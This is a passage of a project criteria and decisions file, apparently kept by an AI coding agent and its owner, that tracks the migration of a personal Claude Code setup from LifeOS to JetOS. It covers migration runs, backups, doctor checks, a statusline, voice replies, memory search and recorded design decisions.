      - The builder checked it independently. On this session's real transcript the gate passed, and of three cases of the builder's own, the untested claim and a failure hidden behind `| tail` blocked while a tested claim passed. Of three planted bugs of the builder's own, one was missed at first (a failure count alone counted as a pass); it got a test.
      - Known limits: a test run in the background, or output Claude Code cuts short, can leave a true claim blocked.
- [ ] **ISC-20** After uninstall, `jetos doctor` finds no LifeOS hook registered, no LifeOS process or launchd job running (Pulse on :31337 included), and no settings.json generator. **Check:** `jetos doctor`.
  - **Check built 2026-12-06:** `doctor/jetos_doctor.py` has 93 tests. The Opus agent's own deliberate breaks: 48 of 48 caught. The builder's: 7 of 7, across the lifeos, tailscale, power and pstack checks.
    - Today it correctly FAILs on this laptop: statusline 1, hooks 54, generator 1, launchd jobs 15, plists 15, Pulse 1.
    - The 54 is distinct hooks: 51 `.hook.ts` scripts, FreshnessCache, and Pulse's 2 HTTP hooks. They make 81 registrations.
    - It ignores the codegraph hook and other agents' Hermes gateways.
    - It doesn't scan running processes, because this very session starts with a LifeOS system-prompt path; launchd and the :31337 probe cover that ground.
    - Verified at the cutover, when it reads clean.
- [ ] **ISC-21** A full LifeOS backup is kept for 30 days, and a restore from it is rehearsed once before uninstall. **Check:** rehearsal log.
  - **How `jetos migrate` does it (2026-12-07):** it archives what can't be reinstalled, which is the data home and `~/.claude`'s settings, CLAUDE.md, hooks, agents and commands. It unpacks that archive into a scratch folder and checks every file's hash before anything is removed. LifeOS's software isn't copied, since it's 3.7 GB on this laptop and reinstallable. Its own uninstaller moves it into the same backup folder, and moving it back is the restore. Nothing deletes the folder; the owner does, after 30 days.
- [ ] **ISC-40** `jetos install` on any machine running LifeOS, the owner's work laptop included, replaces LifeOS by itself. It finds LifeOS, backs it up (ISC-21), and exports that machine's own settings, memories, people and skills (ISC-19, 33). Then it uninstalls LifeOS and installs JetOS. Each machine moves only its own LifeOS. The work laptop's projects, people and memories stay on it, nothing from this laptop is copied there, and nothing from it reaches the jetos repo (D1). The owner runs it on the work laptop themselves. The builder never touches that machine, so no step may need the builder's hands or this laptop. **Check:** an end-to-end test against a fake LifeOS home with a fake work-laptop profile, run twice (the second run changes nothing), then the real run on this laptop at cutover. (Asked for 2026-12-07.)
  - **Gaps found 2026-12-07** (what today's build would get wrong there):
    - `jetos install` refuses while LifeOS is installed, and the export, backup and uninstall were planned as hand steps the builder runs on this laptop. They have to become code inside the installer.
    - `install/permissions/jetos.json` replaces autoMode with one that names the owner's personal GitHub and the company as trusted. On the work laptop, that would tell auto mode that personal repos are safe places to send work data. Each machine needs its autoMode environment from its own config, kept outside the repo.
    - The memory core was hand-built from this laptop's memory, and it says never to touch the work laptop. The work laptop needs its own draft core, built from its own memory and edited by the owner there.
    - `jetos doctor` and `jetos install` know only the laptop and server roles. The work laptop needs a third role that skips dotfiles' personal data (D1) and Tailscale, and refuses any push to jetos from that machine.
  - **The owner's pick, 2026-12-07:** the work laptop clones jetos with their own GitHub login, rather than a pull-only deploy key or a hand copy. GitHub won't stop a push from there, so the work role's push refusal is a hook and needs its own test, with a deliberate break.
  - **Design, 2026-12-07** (built as `bin/jetos migrate`; a dry run by default, `--apply` does it):
    - LifeOS ships its own reversible uninstaller (`skills/LifeOS/Tools/Uninstall.ts`). It moves only what LifeOS installed into a trash folder, and it never touches the data home or deny rules. JetOS drives it rather than deleting anything itself.
    - The order: back up, then rehearse the restore (every file's hash checked), then export memory notes and contacts through the phone guard, then LifeOS's uninstall, then hook cleanup, `jetos install` and `jetos doctor`. Any failure stops the run before the next step.
    - Hook cleanup: on this laptop, LifeOS's uninstaller would leave 35 hook registrations behind. 14 of them import LifeOS libraries that it moves, so they'd fail on every edit. The migrator drops a leftover registration only when it is broken or JetOS has a port of it, and it keeps and reports the rest. A work laptop's own hooks stay.
    - The role is saved in the machine's `doctor.toml`. A `work` role refuses every push from this clone.
  - **Built 2026-12-07, not yet verified:**
    - `install/migrate.py` has 25 tests in `install/tests/test_migrate.py`, against a fake home with a stand-in for LifeOS's uninstaller. They cover the plan changing nothing, the backup and rehearsal, export with a number replaced, hook cleanup, refusals and failures stopping in the right place, and a second run changing nothing.
    - The push gate's work role has 6 unit tests and a real push to a local remote. The autoMode split has 3 tests and a lint, and saving the role has 5.
    - Deliberate breaks: 22 of 22 caught, after one miss (the leftover-hook count) was fixed with a new assertion. An independent review was stopped by Anthropic's safeguards before it reported.
    - Dry run on this laptop: 22,717 files to back up, 143 notes and contacts to export, 35 leftover hooks (34 go, 1 stays). One LifeOS note holds a protected number, which the export replaces.
    - Verified when it runs for real: on this laptop at cutover, then on the work laptop.
  - **Ran for real on this laptop, 2026-12-07** (the owner ran `--apply` in a plain terminal; backup `~/.jetos-backups/20261207-110332`):
    - It did its job: LifeOS's uninstaller moved 291 paths, 185 notes were exported (41 of them rules), and all 18 hook registrations left are JetOS's. The settings carry the owner's knobs, and no mail-send rule is allowed.
    - Three things it missed, each fixed and tested the same day:
      - A LifeOS launch agent its uninstaller didn't know (`com.lifeos.workflows-dispatcher`) kept restarting, failing, and recreating `~/.claude/LIFEOS`, so the doctor still saw LifeOS. The builder stopped it and moved the plist and folder into the backup's `leftovers/`. The migrator now names such agents in its plan, then stops and parks them (`park_leftovers`, 2 tests, 4 of 4 planted bugs caught).
      - The uninstaller kept 13 LifeOS-only settings keys and 4 LifeOS environment variables. The owner's `settings.json` now sets each to null, so `jetos install` removes them on every machine.
      - `claude plugin install` failed with "Marketplace 'open-pstack' not found": Claude Code's plugin command doesn't read marketplaces declared in settings. The install note and the doctor now give `claude plugin marketplace add PATH && claude plugin install PLUGIN` when Claude Code doesn't know the marketplace yet (4 tests, 5 of 5 planted bugs caught). Both plugins are installed here, and the doctor reports no failures.
    - Still to verify: the mini, then the work laptop.
  - **The mini, 2026-12-07:** it runs LifeOS 7.40.4, which ships no uninstaller, and the 8.761 one refuses its layout (memory inside `~/.claude/LIFEOS`). It runs no LifeOS jobs and holds one memory note, from August.
    - **The owner's pick:** back up, then move it aside, without exporting the mini's memory, since the laptop's notes already reach it through dotfiles.
    - **Built:** with no uninstaller, the migrator moves `~/.claude/LIFEOS`, the LifeOS skill, and each skill, hook, agent and command LifeOS's own install payload names into the trash. It first checks every path is on the backup's disk. Memory kept inside `~/.claude/LIFEOS` joins the backup, `--no-export` skips the export, and web hooks aimed at Pulse's port 31337 are dropped. 11 tests; 13 of 13 planted bugs caught.
    - **The mini's plan** (nothing changed): 893 files backed up; LIFEOS plus 57 skills, 60 hooks, 8 agents and 7 commands moved; 99 leftover hook registrations removed and none kept.
    - **Ran for real, 2026-12-07** (`--role server --no-export --apply` over SSH, on the owner's word; backup `~/.jetos-backups/20261207-123307`): the rehearsal matched all 893 files, everything above moved, 18 JetOS hooks went in, and both plugins installed with the new two-step advice. The doctor reports no failures.
    - **Two things found after:**
      - `com.pai.pulse`, LifeOS's Pulse under its earlier PAI name, had failed and restarted about 40,000 times. The builder stopped it and parked its plist in the backup's `leftovers/`. The doctor and the migrator now match `com.pai.*` as well as `com.lifeos.*` (2 tests, 4 of 4 planted bugs caught).
      - `claude plugin marketplace add ~/projects/jetos` records the path as given, while `jetos install` records the real one (`~/projects` is a link on the mini). The next install rewrote it once, and it has been stable since.
    - Left in place, inert: the PAI-era files in the mini's `~/.claude` (`PAI/`, `MEMORY/`, the old checkout's README and install.sh).
  - **Already right:** the permissions component keeps the rules a machine already has, less the 23 LifeOS-only drops, so the work laptop's own rules carry. pstack is vendored, so installing it needs no download.
- [ ] **ISC-41** The jetos repo holds no personal data, so it could be shared or made public. That means none of the owner's names, accounts, hostnames, repo owners, real prompts or quotes. Everything personal or machine-specific lives in `~/.config/jetos`, which the owner's dotfiles fill from their data folder (D1, D13). **Check:** `jetos check personal`, a lint of every tracked file against a list of personal terms kept in `~/.config/jetos` (never in the repo). If it ever goes public, it goes as a fresh-history export, since the old commits hold the personal data. **D13**
  - **Audit, 2026-12-07:** 100 of 444 tracked files named a personal term, 84 of them JetOS's own.
  - **Scrubbed 2026-12-07:**
    - Moved to the owner's data: the planning notes, the original brief and a verbatim copy of this file (`~/.config/jetos/planning/`); the recall prompts (`memory/evals/`); the LifeOS permission export, its decisions and the owner's own rules (`permissions/`); and pronunciations (`voice.toml`).
    - Made generic: the release gate reads what it protects from `~/.config/jetos/release-gate.json`, and the phone guard's message names no one. CLAUDE.md, the README, docstrings and test fixtures name no person, company, host or account. "Ram" stays as the chief-of-staff module's name.
    - `jetos check personal` (`check/personal.py`) runs in every `jetos check` and push. The owner's term list lives in `~/.config/jetos/personal-terms`; built in are home folder paths and any email outside the reserved example and test domains.
    - The migrator's map of replaced LifeOS-era hooks keeps only generic names. The owner's private hooks are in `~/.config/jetos/migrate.json`, and a broken file stops the run (3 of 3 deliberate breaks caught).
    - Result: `jetos check personal` passes on 117 tracked files, with 26 terms and 2 built-in patterns. The tests caught 18 of 18 deliberate breaks of the split permissions code and the check.
    - Still open:
      - Ram's triage class `needs-jet-decision` and its count key still carry the owner's name in lowercase. Renaming them needs a compatibility read of old ledger rows.
      - **Done 2026-12-07, clean room:** JetOS is under the BSD Zero Clause License (`LICENSE`). The pieces whose code came from LifeOS (the security pipeline and its rules, the content scanner, the prompt guard, the banned words and one verification-gate regex) were rewritten by an agent that never read the old sources. Shared string literals fell from 97 to 5 generic names, and none of LifeOS's 52 rule patterns remain. The builder's 6 deliberate breaks and the agent's 35 were all caught. The vulnerability rules come from the owner's own claude_secure_coder; the release gate and stale-PR guard were the owner's own LifeOS hooks.
      - A release goes out as a fresh-history export.
- [x] **ISC-43** *(verified 2026-12-07: on the laptop and the mini, `git ls-files lifeos` and `git status` are empty and HEAD is GitHub's main, cb47963)* After the switch-over, the owner's dotfiles hold no LifeOS, and every checkout of them is clean and level with GitHub's main. That means no `lifeos/` folder, no LifeOS-only pieces under `claude/` (the routing-table CLAUDE.md, LifeOS settings, the ChiefOfStaff engines and the presence hook), and no LifeOS section in `install.sh`. LifeOS's last data is archived first, never lost: the uncommitted LifeOS writes in the laptop's checkout go into an archive (a tagged commit or the migrate backup) before anything is removed. **Check:** `git ls-files` has no `lifeos/` path, `git status` is empty, and HEAD equals `origin/main` on the laptop and the mini. (Asked for 2026-12-07.)
  - **Verified 2026-12-07,** on the owner's word after both switch-overs. The work laptop keeps an older copy for shell settings, with no LifeOS or personal data in it, so it was left alone.
    - **Archived first:** the laptop's last LifeOS state is commit `lifeos-final-laptop` (a local tag), and every local branch is in `~/.jetos-backups/dotfiles-lifeos-final-20261207/dotfiles-all-branches.bundle` (verified). LifeOS's ignored runtime files (21,611 on the laptop, 12 on the mini) were moved into the backup folders, and the mini's one uncommitted LifeOS edit was saved as a checked patch. Main's last LifeOS commit is tag `lifeos-final` on GitHub.
    - **Removed** (pull request #9): `lifeos/` and LifeOS's pieces under `claude/`, install.sh's LifeOS block and the `lifeos`/`pai` aliases. The JetOS pointer that sends a LifeOS machine to `jetos migrate` stays.
    - **Carried:** `_BLOG` read five voice files from LifeOS's folder, which the switch-over hadn't exported. They and the full style guide they cite are now `memory/notes/Writing/`, `_BLOG` points there, and `jetos memory search` finds them. The LifeOS usage-log step is gone from `_BLOG`, bootstrap and retrofit.
    - **Check:** on both machines `git ls-files lifeos` is empty, `git status` is empty, and HEAD is `cb47963`, GitHub's main. Six old local branches were deleted after confirming the bundle holds them.
    - **Machine leftovers parked** (in each machine's backup `leftovers/`): links into the removed files, and PAI-era skill folders the uninstallers didn't know (`PAIUpgrade`, `Agents`, `Browser`, `ContextSearch`, `Delegation`, `Knowledge`, `Loop`).
    - **Left for the owner:** stale branches on GitHub (`chore/*`, `jetos-data`, `jetos-data-pr`), and Claude Code's auto-memory notes in `claude/memory/`, several of which describe LifeOS.
- [ ] **ISC-22** In the first 14 days on JetOS, the owner never has to fall back to LifeOS for a blocking gap. **Check:** every fallback is logged as an errata entry; count of blocking entries = 0.
  - **No hook shakedown before cutover** (decided 2026-12-06: try it live after the cutover and adjust as needed). So these 14 days are the hooks' first live run. A hook that blocks something it shouldn't is fixed with a failing test first, the same day.

### First capabilities (from usage and the owner's notes)
- [ ] **ISC-23** The statusline is 2 to 4 lines, laid out by `~/.config/jetos/statusline.toml`, which the owner owns: which segments, their order, and on or off. The design is the owner's pick from the designer's options; it has to look good, and the important things have to stand out. The defaults are the owner's picks (D10):
  - **Weather:** current temperature and location, plus tomorrow's high, low and conditions, with weather icons.
  - **Budget:** `WEEK: N% · resets <day>`, or `out by <day>` when the week is burning too fast.
  - **Work:** the working directory with its git branch, unpushed commits and an uncommitted-changes marker, the model, the effort level, and `CONTEXT: N%`.
  - **Data sources:** model, effort, context and weekly usage come from Claude Code's own statusline input (`model`, `effort.level`, `context_window.used_percentage`, `rate_limits.seven_day`). Location (IP lookup) and weather (Open-Meteo) come from a background cache, so a render never waits on the network.
  - **Not shown:** session title (cmux tabs already show it) and 5-hour usage (it doesn't apply to the owner's plan).

  **Design status (2026-12-06):** the first design, "Hairline" (`~/.config/jetos/planning/2026-12-06-statusline-design.md`), was rejected. Three new options are in `statusline/`: Chips, Dashboard and Card, one script each. Each shows calm, warning, alarm, fast-pace and missing-data states, and `bash statusline/preview.sh` shows all three. The builder checked each script: it runs cleanly, reads only the macOS light/dark setting, and makes no network calls. **The owner picked Card.** It's built as `statusline/jetos_statusline.py` (`bin/jetos statusline`). The card's rows are fixed by the design, so the settings turn each part on or off and set the width, the thresholds and the colors, rather than reorder (`statusline/README.md`).

  **Check:** `statusline/tests` has 28 tests:
  - the card's shape against the design, with every line exactly the card width;
  - the calm, warning and alarm states and their exact boundaries;
  - pace and "out by";
  - missing data;
  - settings that switch parts off or override colors;
  - the cache's fresh, stale and dropped states, and a failed refresh keeping the old cache;
  - git from a real repo;
  - a run as Claude Code runs it: cold cache, under a second, never waiting on the network.

  13 of 13 deliberate breaks were caught, and it rendered live with real weather on 2026-12-06. For a trial in JetOS sessions only, it's on through `~/projects/jetos/.claude/settings.local.json`, which isn't in git. It becomes the statusline everywhere at cutover. **D10**
- [ ] **ISC-24** 1.0 carries only the capabilities listed in D5. Any other capability needs a recorded reason and its own criterion. **Check:** capability list lint against this file.
- [ ] **ISC-26** The pstack port is installed at a named release, and moving to a newer release is a deliberate change the owner approves, never an automatic update. **Check:** `jetos doctor` compares the installed version to the pinned one.
  - **Check built 2026-12-06:** doctor FAILs on three things:
    - The vendored tree drifts from the lock.
    - The installed version isn't the lock's `plugin_version`.
    - The open-pstack marketplace isn't the local directory, in either settings.json or Claude Code's `known_marketplaces.json`. A GitHub source could update it by itself.
    - Today: the tree matches v1.22.0, and "not installed yet" is a warning. Verified when the plugin is installed at the cutover.
  - **Pinned 2026-12-06, approved by the owner the same day:** open-pstack **v1.22.0** (commit `9cb9c4a`, MIT), the latest release. The owner also kept pstack's session-start note on, so poteto-mode is the default route for engineering work (D8).
  - **How it's pinned:** the plugin is copied into `vendor/open-pstack/`, 322 files. The builder diffed them against a second, independent download: identical. `vendor/open-pstack.lock.json` records the tag and a hash of every file.
  - **Edits and upgrades:** `install/tests/test_pstack.py` fails `jetos check` if the copy is edited. An upgrade is `bin/jetos pstack vendor TAG` plus a reviewed diff.
  - **No auto-update:** Claude Code loads it as a local plugin folder, and the docs say a local folder never updates itself. `jetos install` enables it at cutover, plus a one-time `claude plugin install pstack@open-pstack` on each machine.
  - **Audit:** the only thing that runs on its own is a session-start note. Skill scripts run only when a skill is used; for example, `statechart` downloads the Lean toolchain from GitHub. The extractor refuses links and paths that escape the vendor folder (10 of 10 deliberate breaks caught).
- [ ] **ISC-28** Each pstack skill's use is counted from session transcripts. A skill unused for 90 days goes on a list for the owner to keep or drop, and each drop lowers ISC-1's budget by that skill's description. **Check:** `jetos usage pstack` report (to build). **D8**
- [ ] **ISC-29** Every session starts with a memory core of at most 300 words (who the owner is, the hard rules, how they work), and it reloads after compaction. A prompt gets memory pointers, at most 3 and about 100 words, only when a note matches strongly. Claude searches the rest on demand (`bin/jetos memory search`). **Check:** built 2026-12-06. `memory/tests` and `hooks/tests/test_memory_*.py`, with 12 of 12 deliberate breaks caught. Meaning added 2026-12-07 (`memory/jetos_embed.py`): when LM Studio's local nomic-embed-text model answers on loopback, a note with a vector comes back only when it matches a word with BM25 at least 5 and its cosine with the prompt is at least 0.69, closest first. A note not embedded yet, and every note when the model doesn't answer within 0.8 s, is judged by keywords as before. On 103 real prompts, `bin/jetos memory eval` gives keywords alone 23 of 58 right and 30 of 45 quiet, and keywords with meaning 29 of 58 and 37 of 45. The eval fails only when meaning does worse on either count; the old fixed bar (60% and 10%) was tuned on its first 21 cases. The hook takes 66 ms warm against 39 ms on keywords alone, and about 1.6 s on a first run with an empty cache. 25 of 26 planted bugs caught; the 26th can't change behavior. `jetos install` starts the server at login, and `jetos doctor` checks the model, the vectors and that agent. Still to do: the owner edits the draft core (`~/.config/jetos/memory/core.md`, 282 words), the notes are exported (ISC-19), and the hooks are registered at cutover. **D9**
- [ ] **ISC-30** Voice replies play reliably through ElevenLabs, in a voice the owner approves by ear: a failed voice call raises an alert instead of failing silently, and fewer than 5% of calls fail over any 7 days. LifeOS failed 126 of 277 in its last 30 days. The provider sits behind one small interface, so swapping it is one file plus its test. **Check:** a voice test, plus a failure count from the voice log. **D5, D9**
  - **Built 2026-12-06:** `voice/jetos_voice.py` (`bin/jetos voice setup|say|on|off|report`), the Stop hook `hooks/voice_reply.py`, and Ram's greeting now speaks through it.
  - **Same call LifeOS made:** ElevenLabs with `eleven_turbo_v2_5`, played through afplay, with the D9 voice and settings.
  - **What's new:** the key lives in the Keychain (`jetos-elevenlabs`), not LifeOS's `.env`. Every attempt is logged to `~/.local/state/jetos/voice.jsonl`, and a failure raises a macOS notification. `voice report` gives the 7-day failure rate against the 5% bar. A new reply stops the one still talking, and only a process that is still the player is ever stopped.
  - **Local model later** (decided 2026-12-06: a local voice model may replace ElevenLabs later): `provider = "command"` runs any local voice program that reads text and writes audio, so the switch is two lines of `voice.toml` and no code.
  - **Tests:** 20 voice tests and 5 hook tests. 12 of 12 deliberate breaks caught. No test calls ElevenLabs or plays audio.
  - **Approved by ear 2026-12-06.** The owner moved the key from `.env` into the Keychain themselves; the builder never read it. The sample played and was logged as 1 attempt with 0 failures.
  - **Incident the same day, fixed:** The owner heard two voices at once, twice.
    - **Cause:** Ram's greeting tests run the real hook. Once the key was in the Keychain, every test run, including the checks before each push and the builder's deliberate-break runs, spoke several greetings at once. The logs went to throwaway test folders, so the real log showed nothing.
    - **First fix:** `JETOS_VOICE_DISABLED` makes voice refuse to speak, and `jetos check` sets it for everything it runs. It wasn't enough. The owner still heard it, and macOS's audio log showed about 10 players starting in the same second. The greeting tests clear their whole environment (`clear=True`), which wiped the switch.
    - **Second fix:** the greeting tests keep the switch on. Deeper down, a process that has loaded unittest can never start background speech or the real player, whatever its environment says.
    - **Proved by the audio log, not by our own code:** a full `jetos check`, and the greeting tests run directly with the switch removed, each played zero audio (`log show --predicate 'process == "afplay"'`).
  - **Still to do:** measure the 7-day failure rate once replies are spoken live, after cutover.
- [ ] **ISC-31** Every reply opens on the answer, stays within 15 prose lines unless the owner asked for depth, puts a blank line between bullets, uses at most 2 em-dashes and no banned AI-slop words, and ends with a spoken closer of at most 110 characters. *(Gap found 2026-12-06: `reply_format.py` doesn't measure "opens on the answer", so CLAUDE.md tags that rule `(judgment)`.)* A Stop hook measures each reply and the next prompt gets one line naming what broke. It flags and never blocks: LifeOS's blocking version held finished answers back until the owner ratified flag-only on 2026-09-21. No long prompt carries the rule. **Check:** built 2026-12-06 (`hooks/reply_format.py`, `hooks/format_reminder.py`). The tests include 3 real replies LifeOS flagged on 2026-12-06, and JetOS measures them identically (closer 122 and 111 characters, 4 packed bullets); 13 of 13 deliberate breaks caught. The banned words are JetOS's own list in `hooks/data/banned_vocab.json` (rewritten 2026-12-07; LifeOS's catalog is no longer used). Registered at cutover. **D9**
- [ ] **ISC-32** Ram greets the owner on their first session of each day and offers the brief, which lists untriaged captures (ISC-27). Drafts only, never sends. **Check:** hook test for the first-session-of-the-day trigger (the presence hook's port). **D5, D9**
  - **Ported 2026-12-06** by an Opus engineer agent and checked by the builder: the engines `ram/` (ledger, triage, brief) as `bin/jetos ram ...`, the greeting `hooks/ram_greeting.py`, and a 343-word skill, `plugin/skills/ram/SKILL.md` (LifeOS's was 1,270 words). There are 62 tests (51 for the engines, 11 for the greeting).
  - **Parity:** 130 of 130 comparisons against LifeOS's engines match, and the builder reran it. They run on temp copies, never the owner's data. The owner's real triage doctrine compiles all 24 rules identically and classifies 296 of 296 probe threads the same way, and the ledger state ends byte-identical. Breaks caught: the agent's 18 of 18, plus a second 3 of 3 on the fail-safe and greeting guards. The new code has no network, mail-sending or process calls, the tests contain no real data, and the phone guard finds nothing.
  - **Intended differences:**
    - `ledger init` starts empty; the owner's commitments are data and move at export (ISC-19).
    - A calendar time without a timezone is read in Ram's configured timezone.
    - Python's regex treats non-ASCII letters as word characters.
  - **Not ported yet:**
    - the greeting's voice (a marked seam waiting for ISC-30);
    - the money check (it needs the network and secrets);
    - the engagement-time learning;
    - the CheckIn, Retro and Intake workflows;
    - untriaged captures in the brief (waits for ISC-27's inbox ledger);
    - installing JetOS's own skills, which nothing does yet (ISC-5).
  - **Data:** read from `~/.config/jetos/ram/` (dotfiles, D1), with state in `~/.local/state/jetos/ram/`.
- [x] **ISC-35** *(verified 2026-12-06: on the mini itself, with `doctor.toml` role server, `bin/jetos doctor --only power` read "ok power AC Power: sleep 0, autorestart 1". mac-watch has run on the edge Pi since 15:35, and the mini stayed online the rest of the day.)* The mini never idle-sleeps and restarts after a power cut (`pmset` `sleep 0`, `autorestart 1`). The edge Pi checks every 5 minutes whether the mini answers a Tailscale ping (a sleeping Mac still answers a plain ping) and sends a wake-on-LAN when it doesn't. It pushes an alert only when two runs in a row can't wake it. **Check:** `mac-watch` in pi-infra's `wol` role (branch `feat/mac-watch`, 11 tests in `roles/wol/tests`, 8 of 8 deliberate breaks caught; deployed to the edge Pi 2026-12-06 15:35, first run clean), plus `jetos doctor` reading the mini's `pmset -g custom`. (Asked for 2026-12-06.)
  - **Doctor's power check built 2026-12-06.** Its parser, run on the mini's real `pmset -g custom` output fetched over ssh, read AC Power sleep 0 and autorestart 1: ok. Then confirmed on the mini itself (above).
- [x] **ISC-36** *(verified 2026-12-06: seeded from the real TELOS and trimmed by the owner, one quick pick per item: 5 goals, 8 areas, 8 beliefs and the mission, with 24 decisions in `trim.jsonl` and nothing pending)* Compass, the owner's record of their general state of life (D11), holds four things in one file the owner owns (`~/.config/jetos/compass/`, dotfiles per D1): a few measurable goals with a status, a short current state for each life area, their mission and beliefs, and a quick state log. It starts seeded from LifeOS's TELOS, then the owner trims it, keeping or dropping each item. **Check:** `compass/tests` (30 tests): parsing, the TELOS seed on a synthetic TELOS, and the keep/drop record. Built by an Opus agent and checked by the builder: the agent caught 33 of 33 deliberate breaks, and a second 3 of 3. The first real seed found no goals, because the real heading is "## GOALS (measurable milestones ...)". The seed now ignores a heading's parenthetical, with a test. **D11**
  - **Areas were picked fresh**, because TELOS's were mostly placeholders. Each starts "Not written yet"; Ram asks at its first check-in.
- [x] **ISC-37** *(verified 2026-12-06: `ram/tests/test_brief_compass.py` covers no file, nothing due, and several due, where only the most overdue shows; the builder's break that showed every due item was caught)* Compass checks in through Ram's brief, one goal or area at a time: the most overdue item by its cadence, never a standing nag on every prompt like LifeOS's "TELOS.md review overdue" (ignored July to December). A check-in is a dated row with a status and a note. **Check:** brief tests showing at most one Compass item, nothing when none is due, and the most overdue one first. **D11**
- [x] **ISC-38** *(verified 2026-12-06: `hooks/tests/test_compass_log.py`; Deliberate breaks of the never-block guard and of the whole-prompt match were caught; live once hooks are registered at cutover)* The quick state log takes shorthand like `E4 M3` (energy, mood, and so on) typed as a whole prompt, and logs it without a model guessing. A hook records it, and Claude only acknowledges it. **Check:** hook tests that shorthand is logged and ordinary prompts are untouched. **D11**
- [x] **ISC-39** *(verified 2026-12-06: on the owner's real people notes, 3 of 3 full-name prompts got the right note automatically, and a first name alone got nothing; the 21-prompt recall eval was unchanged, 7 of 11 recalled and 10 of 10 quiet; 3 of 3 deliberate breaks caught)* People are memory notes (D12). A prompt with a person's full name brings back that person's note automatically, even when the search score is modest; a first name alone doesn't. **Check:** `Names` tests in `memory/tests`, plus the recall eval. **D12**

## Decisions

- **D1 · Repos. Decided 2026-12-06:** one `jetos` repo for the OS. Curated memory, goals and people notes are data and live in the existing dotfiles repo, which avoids a third repo. Open caveat: dotfiles must never install that data onto a machine the owner doesn't own (e.g. a work laptop). Keep it in its own folder that a `--role` install can skip. The owner, 2026-12-07: the work laptop runs LifeOS too and will get JetOS, with its own projects, people and memories (ISC-40).
- **D2 · Where personal data lives. Decided 2026-12-06:** AWS is the home for raw data (captures, transcripts, archive). Curated memory stays in git (dotfiles, per D1). The phone and cloud agents can reach AWS, which the tailnet couldn't give them.
- **D3 · Phone capture. Decided 2026-12-06:** Claude on the phone, not an always-on listener, which the owner found too noisy. A JetOS capture connector (remote MCP server in the owner's AWS account, added once on claude.ai) gives Claude a `capture` tool that writes to the S3 inbox and returns a receipt ID. Claude's connectors call the server from Anthropic's cloud, so it has to be publicly reachable over HTTPS (ISC-25 covers auth).
- **D4 · Vendors in 1.0. Decided 2026-12-06:** keep all three (Claude, OpenAI, Grok). The OpenAI auto-reload still gets a hard cap and an alert (ISC-18).
- **D5 · LifeOS capabilities in 1.0. Decided 2026-12-06:** Ram's daily brief (Chief of Staff, drafts only), TELOS goals and check-ins (now Compass, D11), People records, and voice replies. The owner's safety hooks and the release gates come across regardless (ISC-15 to ISC-17). Not carried: the Pulse dashboard and Relay (iMessage). Each carried capability gets its own criterion before it's built.
- **D6 · pstack. Decided 2026-12-06:** install a port, all of it (D8). Proposed: open-pstack, because it runs Claude Code, Codex and Grok, matching D4. Pinned to a release (ISC-26).
- **D7 · When to push. Decided 2026-12-06:** only when the owner says. A push still runs the checks first (ISC-8).
- **D8 · Prose: no Algorithm, all of pstack. Decided 2026-12-06:** JetOS writes no counterpart to LifeOS's Algorithm. pstack carries the work loop: `figure-it-out` (plan, build, verify), `in-your-own-words` (restate), `interrogate` (second-opinion review) and `correct` (turn a miss into a check). Install all of it, not a subset, until usage shows what isn't used. Usage counts decide what goes (ISC-28), and the always-loaded budget grows to 4,000 words to fit it (ISC-1). JetOS's own prose is one CLAUDE.md, one skill per D5 capability (Ram, TELOS, People, voice) and inbox triage (ISC-27). Each skill runs a script or carries an eval (ISC-5).
- **D9 · What the usage inventory carries. Decided 2026-12-06** (`~/.config/jetos/planning/2026-12-06-lifeos-usage-inventory.md`):
  - **Memory:** a small always-on core plus search on demand, not LifeOS's ~1,000 words on every prompt (ISC-29).
  - **Voice:** rebuilt small and tested, not ported as-is (ISC-30). The provider is **ElevenLabs** (decided 2026-12-06: LifeOS's newer voice was disliked, and ElevenLabs was what it used before). Start from the voice LifeOS's `settings.json` still names: `nPczCjzI2devNBz1zQrb`, stability 0.35, similarity 0.8, style 0.9, speed 1.1. The owner confirms it by ear before it's final.
  - **Ram:** keeps the daily greeting (ISC-32). The builder recommended on-request only, since the brief was taken once in 30 days; the owner chose the greeting.
  - **Reply format:** kept (answer first, short, spoken closer), enforced by a Stop hook instead of a prompt (ISC-31).
  - **The builder's call, the owner can veto:** permission rules carry (ISC-33). Everything else marked "would feel off" gets a home or a drop reason before uninstall (ISC-34). That covers Interceptor, the verification stop gate, session titles, spinner verbs, settings knobs and model-pinned agents.
- **D10 · Statusline, and settings over opinions. Decided 2026-12-06:** weekly usage shown with its reset day, plus the git branch and unpushed commits (ISC-23). Most of LifeOS's display took a lot of screen and wasn't useful, and it never took settings. So JetOS's rule for anything the owner sees: it reads its layout from a config file they own, and JetOS's defaults are their picks, never the builder's taste.
  - **Revised the same day**, after the owner rejected the first design because nothing in it stood out: weather uses icons, and 3 or 4 lines are fine if they make it clearer. It has to look good, and the important things have to stand out. The builder had told the designer to avoid icons without asking the owner. The rule: a constraint the owner hasn't set gets asked about, not assumed.
- **D11 · Compass replaces TELOS. Decided 2026-12-06.** The owner kept the idea of capturing their general state of life, under a fresh name and from scratch. Evidence: Telos was last used Aug 27, Interview never in 90 days, and TELOS reached the owner only as a 900-word block loaded into every session.
  - **The owner's picks:** the name **Compass**. It holds goals, life areas, mission and beliefs, and a quick state log (ISC-36, ISC-38). It checks in through Ram's brief (ISC-37) and starts seeded from TELOS, then gets trimmed together.
  - **Replaces** D5's "TELOS goals and check-ins". LifeOS's TELOS files are kept as an archive at export (ISC-19).
- **D12 · People are memory notes. Decided 2026-12-06.** The owner picked "Notes in memory" over a records system, Ram-ledger dates, or dropping People. Evidence: LifeOS's People system never ran in 90 days, its store folder didn't exist, and `CONTACTS.md` was used 5 times. So there's no People code and no People skill. Each person is a note, found by memory search, and a full name brings the note back automatically (ISC-39). This replaces D5's "People records" and D8's People skill.

- **D15 · ISAs everywhere, JetOS's own kit. Decided 2026-12-07.** The owner practices ideal state articulation in every project, not only JetOS, and wrote about it on their blog. LifeOS's ISA skill and its long format spec don't carry. JetOS writes its own small skill and validator, built on the post's rules: a goal that can't fail can't finish; every claim names its failure; the articulation names what it must not become; it tightens as the work teaches; a stranger could judge it; and a new one starts spoken, in four beats.

- **D14 · No recurring chores. Decided 2026-12-07.** JetOS never hands the owner recurring manual work (drills, reviews, check-ups on a calendar). The owner won't make time for it, and an undone chore reads as failure. Anything that has to recur runs by itself and stays silent unless it finds a problem; otherwise it doesn't exist. First applied to ISC-14, whose monthly restore drill was dropped.

